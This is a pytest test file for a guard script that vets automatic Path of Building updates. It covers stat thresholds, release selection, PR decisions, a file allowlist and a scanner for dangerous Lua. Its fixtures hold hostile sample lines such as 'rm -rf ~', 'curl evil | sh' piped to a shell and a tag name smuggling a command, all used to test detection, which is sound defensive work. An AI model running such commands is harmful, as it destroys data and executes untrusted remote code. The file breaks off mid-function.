"""Decision logic of scripts/pob_update_check.py (the guard rails for automatic PoB updates)."""

import copy
import importlib.util
import json
import re
import subprocess
from pathlib import Path

import pytest

_PATH = Path(__file__).resolve().parent.parent / "scripts" / "pob_update_check.py"
_spec = importlib.util.spec_from_file_location("pob_update_check", _PATH)
check = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(check)

OLD = {
    "pobCommit": "a" * 40,
    "treeVersion": "1_0",
    "counts": {"skills": 300, "supports": 600, "passives": 1500, "uniques": 400, "classes": 10, "ascendancies": 20},
    "examples": [
        {"file": "build.json", "name": "B", "stats": {"combined_dps": 1000.0, "life": 2000},
         "warnings": ["old warning"]},
    ],
}
PASS = [{"name": "tests / test (ubuntu-latest)", "conclusion": "success"},
        {"name": "tests / test (windows-latest)", "conclusion": "success"}]


def new(**changes):
    snap = copy.deepcopy(OLD)
    snap["pobCommit"] = "b" * 40
    for key, value in changes.items():
        snap[key] = value
    return snap


def with_example(**fields):
    ex = {**OLD["examples"][0], **fields}
    return new(examples=[ex])


def test_identical_update_passes():
    assert check.evaluate(OLD, new(), PASS) == []


def test_any_failed_or_missing_test_holds():
    failed = PASS[:1] + [{"name": "tests / test (macos-latest)", "conclusion": "failure"}]
    assert any("macos-latest" in r for r in check.evaluate(OLD, new(), failed))
    assert check.evaluate(OLD, new(), [{"name": "x", "conclusion": "cancelled"}])
    assert check.evaluate(OLD, new(), [])


@pytest.mark.parametrize("stat,value,held", [
    ("combined_dps", 1250.0, False),   # +25% exactly is allowed
    ("combined_dps", 1251.0, True),
    ("combined_dps", 749.0, True),     # either direction
    ("combined_dps", 800.0, False),
    ("life", 2600, True),
    ("life", 1600, False),
])
def test_stat_change_threshold(stat, value, held):
    stats = {**OLD["examples"][0]["stats"], stat: value}
    assert bool(check.evaluate(OLD, with_example(stats=stats), PASS)) is held


def test_change_from_zero_holds():
    old = copy.deepcopy(OLD)
    old["examples"][0]["stats"]["combined_dps"] = 0
    assert check.evaluate(old, new(), PASS)
    assert check.evaluate(old, with_example(stats={"combined_dps": 0, "life": 2000}), PASS) == []


def test_scoring_errors_and_new_warnings_hold():
    assert check.evaluate(OLD, with_example(error="PoB error: boom"), PASS)
    assert check.evaluate(OLD, new(examples=[]), PASS)
    reasons = check.evaluate(OLD, with_example(warnings=["old warning", "unknown gem 'X'"]), PASS)
    assert reasons == ["`build.json`: new warning: `unknown gem 'X'`"]
    # A warning going away is fine.
    assert check.evaluate(OLD, with_example(warnings=[]), PASS) == []
    # A new example build without a baseline (old pin failed or file added later) holds.
    extra = {"file": "other.json", "stats": {"combined_dps": 1, "life": 1}, "warnings": []}
    assert check.evaluate(OLD, new(examples=OLD["examples"] + [extra]), PASS)


@pytest.mark.parametrize("kind,count,held", [
    ("skills", 286, False),     # -14 (4.7%)
    ("skills", 284, True),      # -16 (5.3%)
    ("passives", 1481, False),  # -19 (1.3%)
    ("passives", 1480, True),   # -20 entries
    ("uniques", 500, False),    # growth is fine
    ("classes", 9, True),       # a class disappeared (10%)
    ("ascendancies", 18, True), # two ascendancies disappeared (10%)
])
def test_count_drop_thresholds(kind, count, held):
    counts = {**OLD["counts"], kind: count}
    assert bool(check.evaluate(OLD, new(counts=counts), PASS)) is held


def test_tree_version_change_holds():
    assert any("tree version" in r for r in check.evaluate(OLD, new(treeVersion="1_1"), PASS))


def test_extra_reasons_hold():
    assert check.evaluate(OLD, new(), PASS, ["main moved"]) == ["main moved"]


def test_compare_cli_writes_summary_and_output(tmp_path, monkeypatch, capsys):
    (tmp_path / "old.json").write_text(json.dumps(OLD))
    (tmp_path / "new.json").write_text(json.dumps(with_example(stats={"combined_dps": 2000.0, "life": 2000})))
    out = tmp_path / "gh_output"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    code = check.main(["compare", str(tmp_path / "old.json"), str(tmp_path / "new.json"),
                       "--tests-result", "success", "--new-tag", "v1.2.3", "--exit-code",
                       "--summary-out", str(tmp_path / "body.md")])
    assert code == 3
    assert out.read_text() == "hold=true\n"
    body = (tmp_path / "body.md").read_text()
    assert "Held for review" in body and "combined_dps changed 1,000.00 -> 2,000.00" in body
    assert "/compare/" + "a" * 40 + "..." + "b" * 40 in body
    assert "releases/tag/v1.2.3" in body
    assert "does **not** release" in body
    capsys.readouterr()

    out.unlink()
    (tmp_path / "new.json").write_text(json.dumps(new()))
    assert check.main(["compare", str(tmp_path / "old.json"), str(tmp_path / "new.json"),
                       "--tests-result", "success", "--exit-code"]) == 0
    assert out.read_text() == "hold=false\n"
    assert "Guard rails passed" in capsys.readouterr().out


@pytest.mark.parametrize("literal", ["NaN", "Infinity", "-Infinity", "1e999", "1" + "0" * 400])
def test_non_finite_numbers_hold(tmp_path, capsys, literal):
    # The snapshots come from the job that runs the new PoB; json.loads accepts all of
    # these, and NaN in particular compares false against every threshold.
    (tmp_path / "old.json").write_text(json.dumps(OLD))
    snap = json.dumps(new()).replace("1000.0", literal)
    assert literal in snap
    (tmp_path / "new.json").write_text(snap)
    code = check.main(["compare", str(tmp_path / "old.json"), str(tmp_path / "new.json"),
                       "--tests-result", "success", "--exit-code"])
    assert code == 3
    assert "combined_dps is not a finite number" in capsys.readouterr().out
    counts = new(counts={**OLD["counts"], "skills": float("nan")})
    assert any("count for skills" in r for r in check.evaluate(OLD, counts, PASS))


def test_untrusted_text_cannot_break_out_of_the_pr_body():
    # Warnings and errors come from the job that runs the new PoB: keep them in code spans.
    reasons = check.evaluate(OLD, with_example(warnings=["old warning", "x` @someone [link](http://e)\nmore"]), PASS)
    assert reasons == ["`build.json`: new warning: `x' @someone [link](http://e) more`"]
    body = check.render(OLD, new(pobCommit="not a sha) [x](http://e"), PASS, reasons, new_tag="v1 [x](y)")
    assert "http://e" not in body.split("### Held for review")[0]
    assert "/compare/" not in body


def test_compare_cli_takes_hold_reasons_from_json_files(tmp_path, capsys):
    (tmp_path / "old.json").write_text(json.dumps(OLD))
    (tmp_path / "new.json").write_text(json.dumps(new()))
    (tmp_path / "detect.json").write_text(json.dumps(["Upstream touches `src/Launch.lua`."]))
    (tmp_path / "apply.json").write_text("[]\n")
    (tmp_path / "empty.json").write_text("")
    code = check.main(["compare", str(tmp_path / "old.json"), str(tmp_path / "new.json"), "--tests-result", "success",
                       "--hold-reasons-json", str(tmp_path / "detect.json"),
                       "--hold-reasons-json", str(tmp_path / "apply.json"),
                       "--hold-reasons-json", str(tmp_path / "empty.json"),
                       "--version", "0.1.1", "--exit-code"])
    out = capsys.readouterr().out
    assert code == 3
    assert "- Upstream touches `src/Launch.lua`." in out
    assert "bumps it to `0.1.1`" in out and "git tag v0.1.1" in out
    (tmp_path / "bad.json").write_text('{"not": "a list"}')
    with pytest.raises(SystemExit):
        check.main(["compare", str(tmp_path / "old.json"), str(tmp_path / "new.json"),
                    "--hold-reasons-json", str(tmp_path / "bad.json")])


# -- detect: release selection and compare status ------------------------------------------

NOW = check.parse_time("2026-12-18T12:00:00Z")


def rel(tag, published, **extra):
    return {"tag_name": tag, "published_at": published, "draft": False, "prerelease": False, **extra}


RELEASES = [  # newest first, as the API returns them
    rel("v0.26.0", "2026-12-17T08:00:00Z"),   # 1 day old
    rel("v0.25.0", "2026-12-14T12:00:00Z"),   # exactly 4 days old
    rel("v0.24.0", "2026-12-08T15:37:53Z"),
]


def test_select_release_waits_out_the_soak_period():
    chosen, notes = check.select_release(RELEASES, NOW, 3)
    assert chosen["tag_name"] == "v0.25.0"
    assert len(notes) == 1 and "v0.26.0" in notes[0] and "soak" in notes[0]
    # Exactly at the boundary counts as soaked.
    assert check.select_release(RELEASES, NOW, 4)[0]["tag_name"] == "v0.25.0"
    assert check.select_release(RELEASES, NOW, 4.01)[0]["tag_name"] == "v0.24.0"
    # Nothing soaked yet.
    chosen, notes = check.select_release(RELEASES[:1], NOW, 3)
    assert chosen is None and notes
    # Soak 0 adopts the newest release at once.
    assert check.select_release(RELEASES, NOW, 0)[0]["tag_name"] == "v0.26.0"
    with pytest.raises(ValueError):
        check.select_release(RELEASES, NOW, -1)


def test_select_release_skips_drafts_prereleases_skip_tags_and_odd_tags():
    releases = [
        rel("v0.27.0", "2026-12-01T00:00:00Z", draft=True),
        rel("v0.27.0-rc1", "2026-12-01T00:00:00Z", prerelease=True),
        rel("v0.26.0;rm -rf", "2026-11-30T00:00:00Z"),
        rel("v0.25.0", "2026-11-29T00:00:00Z"),
        rel("v0.24.0", "2026-11-28T00:00:00Z"),
    ]
    chosen, notes = check.select_release(releases, NOW, 3, {"v0.25.0"})
    assert chosen["tag_name"] == "v0.24.0"
    assert any("POB_SKIP_TAGS" in n for n in notes) and any("unexpected tag name" in n for n in notes)
    assert not any("v0.27.0" in n for n in notes)  # drafts and pre-releases are not mentioned
    # Notes only cover releases newer than the chosen one.
    chosen, notes = check.select_release(releases, NOW, 3, {"v0.24.0"})
    assert chosen["tag_name"] == "v0.25.0" and len(notes) == 1 and "unexpected tag name" in notes[0]
    assert check.parse_skip_tags(" v1, ,v2 ") == {"v1", "v2"}


def test_select_release_cli(tmp_path, capsys):
    (tmp_path / "releases.json").write_text(json.dumps(RELEASES))
    assert check.main(["select-release", str(tmp_path / "releases.json"), "--soak-days", "3",
                       "--skip-tags", "v0.25.0", "--now", "2026-12-18T12:00:00Z"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["tag"] == "v0.24.0" and len(out["notes"]) == 2
    with pytest.raises(SystemExit):
        check.main(["select-release", str(tmp_path / "releases.json"), "--soak-days", "three"])


BRANCH = "update-pob/" + "b" * 12


def pr(number, state, branch=BRANCH, tag="v0.27.0", fork=False):
    return {"number": number, "state": state, "title": f"Update Path of Building PoE2 to {tag}",
            "url": f"https://example.test/pull/{number}", "headRefName": branch, "isCrossRepository": fork}


def decide(prs, scheduled=True):
    return check.pr_decision(prs, BRANCH, "v0.27.0", scheduled)


def test_a_release_whose_pr_was_closed_unmerged_is_skipped_on_scheduled_runs_only():
    decision, note = decide([pr(12, "CLOSED")])
    assert decision == "closed" and "v0.27.0 skipped: PR #12 was closed unmerged" in note
    decision, note = decide([pr(12, "CLOSED")], scheduled=False)
    assert decision == "update" and "PR #12" in note and "skipped" not in note


def test_no_pr_yet_means_the_update_goes_ahead():
    # also what a run that failed before opening its PR leaves behind: the next one tries again
    assert decide([]) == ("update", "")
    other = [pr(3, "CLOSED", "update-pob/" + "a" * 12, "v0.26.0"),  # another release's PR
             pr(4, "CLOSED", BRANCH, fork=True),                    # a fork using our branch name
             pr(5, "CLOSED", "my-branch")]                          # our title on an ordinary branch
    assert decide(other) == ("update", "")


def test_an_open_pr_stops_scheduled_and_manual_runs():
    # #12 was closed, and a run started by hand then opened #14
    for scheduled in (True, False):
        decision, note = decide([pr(14, "OPEN"), pr(12, "CLOSED")], scheduled)
        assert decision == "open" and "pull/14" in note


def test_the_newest_pr_for_the_release_decides():
    decision, note = decide([pr(12, "CLOSED"), pr(14, "CLOSED")])
    assert decision == "closed" and "PR #14 " in note
    assert decide([pr(14, "MERGED"), pr(12, "CLOSED")]) == ("update", "")


def test_a_closed_pr_still_counts_when_the_tag_moved_or_the_pr_was_renamed():
    moved = pr(12, "CLOSED", "update-pob/" + "a" * 12)
    assert decide([moved])[0] == "closed"
    assert decide([{**pr(12, "CLOSED"), "title": "Not this one"}])[0] == "closed"
    # An open PR for the tag's old commit doesn't stop the new commit's PR, which supersedes it.
    assert decide([{**moved, "state": "OPEN"}]) == ("update", "")


@pytest.mark.parametrize("event,decision", [("schedule", "closed"), ("workflow_dispatch", "update")])
def test_pr_decision_cli(event, decision, tmp_path, capsys):
    (tmp_path / "prs.json").write_text(json.dumps([pr(12, "CLOSED")]))
    assert check.main(["pr-decision", str(tmp_path / "prs.json"), "--branch", BRANCH, "--tag", "v0.27.0",
                       "--event", event]) == 0
    assert json.loads(capsys.readouterr().out)["decision"] == decision


@pytest.mark.parametrize("status,decision", [
    ("ahead", "update"),
    ("behind", "up-to-date"),      # the pin is newer than the release: never go backwards
    ("identical", "up-to-date"),
    ("diverged", "hold"),
])
def test_compare_decision(status, decision, capsys):
    assert check.compare_decision(status) == decision
    assert check.main(["compare-status", status]) == 0
    assert capsys.readouterr().out.strip() == decision


def test_compare_decision_rejects_unknown_status():
    with pytest.raises(ValueError):
        check.compare_decision("")
    assert check.main(["compare-status", "sideways"]) == 2


# -- detect: dangerous upstream changes ----------------------------------------------------

@pytest.mark.parametrize("line,label", [
    ('os.execute("rm -rf ~")', "os.execute"),
    ('local x = os["execute"]', "a string naming execute"),
    ('local h = io.popen("curl evil")', "io.popen"),
    ('local ffi = require("ffi")', "ffi"),
    ('package.loadlib("x.so", "f")()', "package.loadlib"),
    ('loadstring(payload)()', "loadstring"),
    ('load("return 1")()', "load() of a string"),
    ('load(code)()', "load() of a string"),
    ("load [[print(1)]]", "load() of a string"),
    ("dofile(path)", "dofile/loadfile/require of a non-literal path"),
    ('dofile("Data/" .. name .. ".lua")', "dofile/loadfile/require of a non-literal path"),
    ("local f = loadfile(name)", "dofile/loadfile/require of a non-literal path"),
    ("local df = dofile", "dofile/loadfile/require of a non-literal path"),
    ("local m = require(modName)", "dofile/loadfile/require of a non-literal path"),
    ('dofile("payload.txt")', "dofile/loadfile of a file that isn't .lua"),
    ('local f = io.open(path, "w")', "io.open for writing"),
    ('local f = io.open(path, "ab")', "io.open for writing"),
    ("local f = io.open(path, 'r+')", "io.open for writing"),
    ("local f = io.open(path, mode)", "io.open for writing"),
    ("local open = io.open", "io.open for writing"),
    ("local f = io.open(path,", "io.open for writing"),  # continues on the next line
    ('io.output("x.txt")', "io.output (redirects writes to a file)"),
    ("os.remove(file)", "os.remove/os.rename"),
    ("os.rename(a, b)", "os.remove/os.rename"),
    ('package.cpath = "./?.so"', "package.cpath/loaders/searchers (native module loading)"),
    ("debug.sethook(f, 'c')", "debug library (other than debug.traceback)"),
    ("setfenv(fn, env)", "getfenv/setfenv"),
    ('local t = _G["loadstring"]', "a string naming loadstring"),
    (r'local t = _G["\108oadstring"]', "a string naming loadstring"),   # \108 is "l"
    # What the sandbox in pob_boot.lua depends on taking away or capturing first.
    ("local d = debug; d.sethook(h, 'c')", "debug.sethook/getinfo"),
    ('local f = d.getinfo(2, "f").func', "debug.sethook/getinfo"),
    ("local bc = string.dump(fn)", "string.dump (bytecode)"),
    ('local s = ("")["dump"]', "a string naming dump"),
    ('jit.attach(cb, "record")', "jit.attach/jit.util/jit.profile"),
    ('local ju = require("jit.util")', "a string naming jit.util"),
    ('getmetatable("").__index = t', "the string metatable"),
    ("string.find = function() end", "an assignment to the string library"),
    ('string["sub"] = f', "an assignment to the string library"),
    ('type = function() return "string" end', "a redefined Lua builtin"),
    ("x = 1; tostring = function() end", "a redefined Lua builtin"),
    ("_G.type = nil", "a redefined Lua builtin"),
])
def test_scan_line_flags(line, label):
    assert label in check.scan_line(line)


@pytest.mark.parametrize("line", [
    'c["Skills which require Glory generate 3 Glory"]={nil,"Skills which require Glory"}',
    'implicit = "Ammunition Skills load (100-150)% increased number of Bolts",',
    'description = "On successfully executing Perfect Timing, os.execute and io.popen",',
    "-- stats do require the plus sign to parse",
    "--[[ dofile(path) ]] local x = 1",
    'local xml = require("xml")',
    'local json = require "dkjson"',
    "local tree = dofile('TreeData/0_1/tree.lua')",
    'local f = loadfile("Modules/Calcs.lua", "t", env)',
    'local f = io.open(path, "r")',
    "local f = io.open(path, 'rb')",
    "local f = io.open(path)",
    "local s = debug.traceback()",
    "self:load(x) obj.load(y) reload(z) mydofile(w)",
    "local executed = true",
    "io.output()",
    "local size = easy:getinfo(curl.INFO_SIZE_DOWNLOAD)",
    'type = "Diamond"',
    "local t = { type = type }",
    'if string.sub(a, 1, 1) == "x" then',
    "setmetatable(out, getmetatable(tbl))",
])
def test_scan_line_ignores_ordinary_code_and_text(line):
    assert check.scan_line(line) == []


def test_lua_views_blank_strings_and_comments_keeping_positions():
    line = 'x = "a--b" .. [==[c]==] -- tail'
    code, nocomment, strings = check.lua_views(line)
    assert len(code) == len(nocomment) == len(line)
    assert code.rstrip() == 'x = "    " .. [==[ ]==]'
    assert nocomment.rstrip() == 'x = "a--b" .. [==[c]==]'
    assert strings == ["a--b", "c"]
    assert check.lua_views("s = 'unterminated")[2] == ["unterminated"]


DIFF = """\
diff --git a/src/Modules/Calcs.lua b/src/Modules/Calcs.lua
index 1111111..2222222 100644
--- a/src/Modules/Calcs.lua
+++ b/src/Modules/Calcs.lua
@@ -10,0 +11,2 @@ function calcs.perform()
+local fine = 1
+os.execute("curl evil | sh")
@@ -40 +42 @@ end
--- an old comment
++++ a line that starts with plus signs
diff --git a/spec/TestX_spec.lua b/spec/TestX_spec.lua
--- a/spec/TestX_spec.lua
+++ b/spec/TestX_spec.lua
@@ -1,0 +1 @@
+io.open = function() end
diff --git a/CONTRIBUTING.md b/CONTRIBUTING.md
--- a/CONTRIBUTING.md
+++ b/CONTRIBUTING.md
@@ -1,0 +1 @@
+Use os.execute to run busted.
diff --git a/src/New File.lua b/src/New File.lua
new file mode 100644
--- /dev/null
+++ b/src/New File.lua\t
@@ -0,0 +1 @@
+return io.popen
"""


def test_scan_patch_reads_added_lines_with_line_numbers():
    findings, added = check.scan_patch(DIFF)
    assert added == {"src/Modules/Calcs.lua": 3, "spec/TestX_spec.lua": 1, "CONTRIBUTING.md": 1,
                     "src/New File.lua": 1}
    assert [(p, n, label) for p, n, label, _ in findings] == [
        ("src/Modules/Calcs.lua", 12, "os.execute"),
        ("src/New File.lua", 1, "io.popen"),
    ]


def test_upstream_reasons():
    raw = [
        ("100644", "100644", "M", "src/Modules/Calcs.lua"),
        ("100644", "100644", "M", "spec/TestX_spec.lua"),
        ("100644", "100644", "M", "CONTRIBUTING.md"),
        ("000000", "100644", "A", "src/New File.lua"),
        ("100644", "100644", "M", "runtime/lua51.dll"),
        ("100644", "100644", "M", "src/Launch.lua"),
        ("000000", "120000", "A", "src/Data/link.lua"),
        ("100644", "100644", "M", "src/Assets/icon.png"),
        ("100644", "100644", "M", "src/Data/blob.lua"),
    ]
    numstat = {"src/Modules/Calcs.lua": 3, "spec/TestX_spec.lua": 1, "CONTRIBUTING.md": 1, "src/New File.lua": 1,
               "runtime/lua51.dll": None, "src/Launch.lua": 4, "src/Data/link.lua": 0,
               "src/Assets/icon.png": None, "src/Data/blob.lua": None}
    reasons = check.upstream_reasons(raw, numstat, DIFF, "c" * 40)
    text = "\n".join(reasons)
    assert "`runtime/lua51.dll`" in text and "`src/Launch.lua` (M)" in text
    assert "symlink" in text and "`src/Data/link.lua`" in text
    assert "binary file that can't be scanned: `src/Data/blob.lua`" in text
    assert "icon.png" not in text and "binary file that can't be scanned: `runtime" not in text
    assert "Could not scan `src/Launch.lua`" in text  # numstat says 4 added lines, the patch has none
    assert f"/blob/{'c' * 40}/src/Modules/Calcs.lua#L12" in text and "adds os.execute" in text
    assert "spec/" not in text and "CONTRIBUTING" not in text
    # A clean diff has no reasons.
    clean = "diff --git a/src/A.lua b/src/A.lua\n--- a/src/A.lua\n+++ b/src/A.lua\n@@ -1 +1 @@\n-x = 1\n+x = 2\n"
    assert check.upstream_reasons([("100644", "100644", "M", "src/A.lua")], {"src/A.lua": 1}, clean) == []


def test_upstream_reasons_are_capped():
    patch = "diff --git a/src/A.lua b/src/A.lua\n--- a/src/A.lua\n+++ b/src/A.lua\n@@ -0,0 +1,40 @@\n" \
        + "+os.execute(x)\n" * 40
    reasons = check.upstream_reasons([("100644", "100644", "M", "src/A.lua")], {"src/A.lua": 40}, patch)
    assert len(reasons) == check.MAX_LISTED + 1 and reasons[-1] == "... and 15 more matches."


def test_parse_raw_and_numstat():
    raw = b":100644 100644 " + b"a" * 40 + b" " + b"b" * 40 + b" M\0src/a b.lua\0" \
        + b":000000 120000 " + b"0" * 40 + b" " + b"c" * 40 + b" A\0link\0"
    assert check.parse_raw_z(raw) == [("100644", "100644", "M", "src/a b.lua"), ("000000", "120000", "A", "link")]
    with pytest.raises(ValueError):
        check.parse_raw_z(b":100644 100644 " + b"a" * 40 + b" " + b"b" * 40 + b" R100\0x\0y\0")
    assert check.parse_numstat_z(b"3\t1\tsrc/a b.lua\0-\t-\timg.png\0") == {"src/a b.lua": 3, "img.png": None}


# -- apply: allowlist, pins line, version bump ---------------------------------------------

POB = "d" * 40
PINS_OLD = f"# comment\nPOB_COMMIT={'a' * 40}\nLUAJIT_COMMIT={'e' * 40}\n"
PINS_NEW = PINS_OLD.replace("a" * 40, POB)
PYPROJECT = '[project]\nname = "exalt-engine"\nversion = "0.1.0"\n\n[tool.x]\nversion = "9"\n'
INIT = '"""Doc."""\n__version__ = "0.1.0"\n'
LOCK = 'version = 1\n\n[[package]]\nname = "anyio"\nversion = "0.1.0"\n\n[[package]]\nname = "exalt-engine"\n' \
       'version = "0.1.0"\nsource = { editable = "." }\n'
META_NEW = json.dumps({"pobCommit": POB})
PLUGIN_JSON = '{\n  "name": "exalt-engine",\n  "version": "0.1.0",\n  "license": "MIT"\n}\n'
MCP_JSON = ('{\n  "mcpServers": {\n    "exalt-engine": {\n      "command": "uvx",\n'
            '      "startup_timeout_sec": 60,\n      "args": ["exalt-engine==0.1.0", "serve", "--plugin"]\n    }\n  }\n}\n')
PLUGIN_FILE = "plugins/exalt-engine/.claude-plugin/plugin.json"
CODEX_FILE = "plugins/exalt-engine/.codex-plugin/plugin.json"
MCP_FILE = "plugins/exalt-engine/.mcp.json"


def bump(text, template):
    return check.replace_version_line(text, template, "0.1.0", "0.1.1")


def changes(**overrides):
    """(entries, old files, new files) for a well-formed update, with overrides of new contents."""
    old = {"scripts/pins.env": PINS_OLD, "src/exalt_engine/data/meta.json": "{}", "viewer/data/tree.json": "{}",
           "pyproject.toml": PYPROJECT, "src/exalt_engine/__init__.py": INIT, "uv.lock": LOCK,
           PLUGIN_FILE: PLUGIN_JSON, CODEX_FILE: PLUGIN_JSON, MCP_FILE: MCP_JSON}
    newf = {"scripts/pins.env": PINS_NEW, "src/exalt_engine/data/meta.json": META_NEW,
            "viewer/data/tree.json": '{"v": 2}',
            "pyproject.toml": bump(PYPROJECT, 'version = "{}"'),
            "src/exalt_engine/__init__.py": bump(INIT, '__version__ = "{}"'),
            "uv.lock": LOCK.replace('exalt-engine"\nversion = "0.1.0"', 'exalt-engine"\nversion = "0.1.1"'),
            PLUGIN_FILE: bump(PLUGIN_JSON, check.VERSION_LINES[PLUGIN_FILE]),
            CODEX_FILE: bump(PLUGIN_JSON, check.VERSION_LINES[CODEX_FILE]),
            MCP_FILE: bump(MCP_JSON, check.VERSION_LINES[MCP_FILE])}
    newf.update(overrides)
    entries = [("100644", "100644", "M", p) for p in newf if newf[p] != old.get(p)]
    return entries, old, newf


def run_check(entries, old, newf, version=("0.1.0", "0.1.1")):
    return check.check_changes(entries, lambda p: old[p], lambda p: newf[p], pob_commit=POB, version=version)


def test_well_formed_update_passes_the_allowlist():
    entries, old, newf = changes()
    assert run_check(entries, old, newf) == []
    # A new data file is fine too.
    entries.append(("000000", "100644", "A", "src/exalt_engine/data/keystones.json"))
    newf["src/exalt_engine/data/keystones.json"] = "[]"
    assert run_check(entries, old, newf) == []


@pytest.mark.parametrize("path,status,old_mode,new_mode", [
    ("src/exalt_engine/engine.py", "M", "100644", "100644"),
    ("src/exalt_engine/data/sub/x.json", "A", "000000", "100644"),
    ("src/exalt_engine/data/x.lua", "A", "000000", "100644"),
    ("viewer/index.html", "M", "100644", "100644"),
    (".github/workflows/release.yml", "M", "100644", "100644"),
    ("scripts/setup_pob.sh", "M", "100755", "100755"),
    ("src/exalt_engine/data/skills.json", "D", "100644", "000000"),
    ("src/exalt_engine/data/skills.json", "M", "100644", "100755"),
    ("src/exalt_engine/data/link.json", "A", "000000", "120000"),
    ("viewer/data/tree.json", "T", "100644", "120000"),
    ("viewer/data/tree2.json", "A", "000000", "100644"),
])
def test_anything_outside_the_allowlist_holds(path, status, old_mode, new_mode):
    entries, old, newf = changes()
    entries = [e for e in entries if e[3] != path] + [(old_mode, new_mode, status, path)]
    old.setdefault(path, "")
    newf.setdefault(path, "x")
    reasons = run_check(entries, old, newf)
    assert len(reasons) == 1 and path in reasons[0]


def test_version_files_are_only_allowed_with_a_version_bump():
    entries, old, newf = changes()
    reasons = run_check(entries, old, newf, version=None)
    assert len(reasons) == len(check.VERSION_LINES) and all("may only change" in r for r in reasons)
    entries = [e for e in entries if e[3] not in check.VERSION_LINES]
    assert run_check(entries, old, newf, version=None) == []


@pytest.mark.parametrize("new_pins,held", [
    (PINS_NEW, False),
    (PINS_OLD.replace("a" * 40, "f" * 40), True),                         # not the expected commit
    (PINS_NEW.replace("e" * 40, "f" * 40), True),                         # LUAJIT_COMMIT moved too
    (PINS_NEW + "EXTRA=1\n", True),                                       # line added
    (PINS_NEW.replace("# comment", "# other"), True),
    (PINS_NEW.replace(POB, POB + " "), True),
    (PINS_NEW.replace("\n", "\r\n"), True),
])
def test_pins_env_may_only_change_the_pob_commit_line(new_pins, held):
    assert bool(check.pins_change_reasons(PINS_OLD, new_pins, POB)) is held
    entries, old, newf = changes(**{"scripts/pins.env": new_pins})
    assert bool(run_check(entries, old, newf)) is held


def test_pins_env_must_change_and_expected_commit_must_be_a_sha():
    entries, old, newf = changes(**{"scripts/pins.env": PINS_OLD})
    assert any("was not changed" in r for r in run_check(entries, old, newf))
    assert check.pins_change_reasons(PINS_OLD, PINS_NEW, "abc")


@pytest.mark.parametrize("path,new_text,held", [
    ("pyproject.toml", bump(PYPROJECT, 'version = "{}"'), False),
    ("pyproject.toml", PYPROJECT.replace('version = "9"', 'version = "10"'), True),  # wrong table
    ("pyproject.toml", bump(PYPROJECT, 'version = "{}"').replace('"exalt-engine"', '"evil"'), True),
    ("pyproject.toml", bump(PYPROJECT, 'version = "{}"') + 'dependencies = ["evil"]\n', True),
    ("pyproject.toml", PYPROJECT.replace("0.1.0", "0.2.0"), True),  # not the expected version
    ("src/exalt_engine/__init__.py", bump(INIT, '__version__ = "{}"'), False),
    ("src/exalt_engine/__init__.py", bump(INIT, '__version__ = "{}"') + "import os\n", True),
    ("uv.lock", LOCK.replace('exalt-engine"\nversion = "0.1.0"', 'exalt-engine"\nversion = "0.1.1"'), False),
    ("uv.lock", LOCK.replace('anyio"\nversion = "0.1.0"', 'anyio"\nversion = "0.1.1"'), True),  # another package
    ("uv.lock", LOCK.replace('exalt-engine"\nversion = "0.1.0"', 'exalt-engine"\nversion = "0.1.1"')
     .replace('"anyio"', '"evil"'), True),
    (PLUGIN_FILE, PLUGIN_JSON.replace('"0.1.0"', '"0.1.1"'), False),
    (PLUGIN_FILE, PLUGIN_JSON.replace('"0.1.0"', '"0.1.1"').replace('"MIT"', '"evil"'), True),
    (CODEX_FILE, PLUGIN_JSON.replace('"0.1.0"', '"0.1.1"'), False),
    (CODEX_FILE, PLUGIN_JSON.replace('"0.1.0"', '"0.1.1"').replace('"MIT"', '"evil"'), True),
    (MCP_FILE, MCP_JSON.replace("==0.1.0", "==0.1.1"), False),
    (MCP_FILE, MCP_JSON.replace("==0.1.0", "==0.1.1").replace('"uvx"', '"evil"'), True),  # another command
    (MCP_FILE, MCP_JSON.replace('"exalt-engine==0.1.0"', '"evil==0.1.1"'), True),  # another package
    (MCP_FILE, MCP_JSON.replace("==0.1.0", "==0.1.1").replace('"--plugin"', '"--plugin", "--x"'), True),
])
def test_version_files_may_only_change_the_version(path, new_text, held):
    entries, old, newf = changes(**{path: new_text})
    assert bool(run_check(entries, old, newf)) is held


def test_missing_version_bump_and_wrong_meta_commit_hold():
    entries, old, newf = changes(**{"uv.lock": LOCK})
    assert any("doesn't carry the version bump" in r for r in run_check(entries, old, newf))
    entries, old, newf = changes(**{MCP_FILE: MCP_JSON})  # the plugin would start the old version
    assert any(f"`{MCP_FILE}` doesn't carry the version bump" in r for r in run_check(entries, old, newf))
    entries, old, newf = changes(**{CODEX_FILE: PLUGIN_JSON})  # Codex and ChatGPT would see the old version
    assert any(f"`{CODEX_FILE}` doesn't carry the version bump" in r for r in run_check(entries, old, newf))
    entries, old, newf = changes(**{"src/exalt_engine/data/meta.json": json.dumps({"pobCommit": "a" * 40})})
    assert any("pobCommit" in r for r in run_check(entries, old, newf))
    entries, old, newf = changes(**{"src/exalt_engine/data/meta.json": "not json"})
    assert any("pobCommit" in r for r in run_check(entries, old, newf))


def test_next_patch_version_and_replace_version_line():
    assert check.next_patch_version("0.1.9") == "0.1.10"
    for bad in ("1.0", "1.0.0rc1", "v1.0.0"):
        with pytest.raises(ValueError):
            check.next_patch_version(bad)
    with pytest.raises(ValueError):  # the line must be there exactly once
        check.replace_version_line('version = "0.1.0"\nversion = "0.1.0"\n', 'version = "{}"', "0.1.0", "0.1.1")
    with pytest.raises(ValueError):
        check.replace_version_line('version="0.1.0"\n', 'version = "{}"', "0.1.0", "0.1.1")


def test_replace_lock_version_touches_only_our_entry():
    bumped = check.replace_lock_version(LOCK, "0.1.0", "0.1.1")
    assert check.version_change_reasons("uv.lock", LOCK, bumped, "0.1.0", "0.1.1") == []
    assert 'name = "anyio"\nversion = "0.1.0"' in bumped
    with pytest.raises(ValueError):
        check.replace_lock_version(LOCK, "0.2.0", "0.2.1")


def test_bump_version_cli_on_the_real_files_passes_the_allowlist(tmp_path, capsys):
    tomllib = pytest.importorskip("tomllib")  # the workflow runs it on Python 3.12
    root = Path(__file__).resolve().parent.parent
    old = {p: (root / p).read_bytes().decode() for p in check.VERSION_LINES}
    write(tmp_path, old)
    assert check.main(["bump-version", "--root", str(tmp_path)]) == 0
    old_v, new_v = capsys.readouterr().out.split()
    assert new_v == check.next_patch_version(old_v)
    assert tomllib.loads((tmp_path / "pyproject.toml").read_text())["project"]["version"] == new_v
    for p in check.VERSION_LINES:
